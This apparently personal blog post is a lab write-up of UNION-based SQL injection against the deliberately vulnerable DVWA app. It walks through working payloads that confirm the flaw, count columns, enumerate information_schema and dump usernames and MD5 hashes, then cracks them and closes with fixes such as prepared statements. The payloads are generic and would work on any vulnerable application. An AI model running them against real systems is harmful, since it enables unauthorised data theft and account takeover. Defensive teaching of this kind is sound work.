---
title: "SQL injection on DVWA: from one quote to cracked passwords"
date: 2026-12-10
description: "How a single input box in DVWA let me read the whole users table with UNION-based SQL injection, crack the password hashes, and what the code should do instead."
tags: [security, sql-injection, web-security, dvwa]
---

One input box. That is all it took. In this lab I took the SQL Injection page of **DVWA** (Damn Vulnerable Web Application, a practice app built to be broken) and went step by step from "is this vulnerable?" to reading every username and password hash in its database.

Everything here was done in my own lab, against an app made for practice. Never try this on a system you do not have permission to test.

📄 The full report with all screenshots is on my [projects section](/#projects) (SQL Injection on DVWA).

## The target

The page asks for a **User ID** and shows the first name and surname of that user. Behind it, the app builds a query roughly like this:

```sql
SELECT first_name, last_name FROM users WHERE user_id = '<what you type>';
```

Whatever I type goes straight inside the quotes. That is the whole problem.

## Step 1: Is it vulnerable?

```sql
' OR 1=1 #
```

The quote closes the string, `OR 1=1` is always true, and `#` comments out the rest of the query. Instead of one user, the page listed **every user**: admin, Gordon Brown, Hack Me, Pablo Picasso, Bob Smith. Confirmed: the input is treated as SQL, not as data.

## Step 2: How many columns?

To pull my own data out later with `UNION`, I need to know how many columns the original query returns.

```sql
1' ORDER BY 1 #   -- works
1' ORDER BY 2 #   -- works
1' ORDER BY 3 #   -- error: Unknown column '3' in 'order clause'
```

So the query returns **two columns**.

## Step 3: Learn about the database

With two columns known, `UNION SELECT` lets me add my own row to the results:

```sql
1' OR 1=1 UNION SELECT 1, VERSION() #
1' OR 1=1 UNION SELECT 1, DATABASE() #
```

The extra row showed the database version (**MySQL 5.0.51a**) and the database name (**dvwa**).

## Step 4: Map the tables and columns

MySQL keeps a catalogue of itself in `information_schema`, and the injection can read it:

```sql
1' OR 1=1 UNION SELECT 1, table_name FROM information_schema.tables
   WHERE table_type='base table' AND table_schema='dvwa' #
```

Two tables: **guestbook** and **users**. Then the columns of `users`:

```sql
1' OR 1=1 UNION SELECT 1, column_name FROM information_schema.columns
   WHERE table_name='users' #
```

`user_id`, `first_name`, `last_name`, `user`, `password`, `avatar`. The interesting ones are obvious.

## Step 5: Read the credentials

```sql
1' OR 1=1 UNION SELECT user, password FROM users #
```

Every username came back with its password hash: admin, gordonb, 1337, pablo and smithy. The hashes are 32 hex characters, which is the shape of **MD5**.

## Step 6: Crack the hashes

MD5 is fast and unsalted here, so common passwords are already in public lookup tables. Using CrackStation, the hashes turned into plain passwords in seconds: `password`, `abc123`, `charley` and `letmein`. (admin and smithy even shared the same hash, so the same password.)

From one text box to working logins for every account.

## How this should be fixed

The report shows the attack. Here is what a developer should do so none of the steps above work:

1. **Use prepared statements (parameterised queries).** The input is sent as data and can never change the query itself. This alone stops every step in this post.

   ```php
   $stmt = $pdo->prepare('SELECT first_name, last_name FROM users WHERE user_id = ?');
   $stmt->execute([$id]);
   ```

2. **Validate input.** A user ID should be a number, so reject anything that is not.
3. **Least privilege.** The web app's database account should not be able to read `information_schema` details or tables it does not need.
4. **Hash passwords properly.** Use a slow, salted algorithm such as bcrypt or Argon2, never plain MD5, so a leaked hash cannot be cracked in seconds.
5. **Do not show database errors to users.** The `Unknown column '3'` message helped me count columns.

## What I took away

SQL injection is old, but it still works wherever input is pasted into a query. The attack was a chain of small, logical steps, and each step only worked because of one root mistake. Fix that one mistake (prepared statements) and the whole chain breaks. Weak password hashing then turned a data leak into account takeover, which is why defence needs more than one layer.

Next, I plan to write up my XSS labs on DVWA. Questions or feedback? Use the feedback box on my [home page](/#contact).
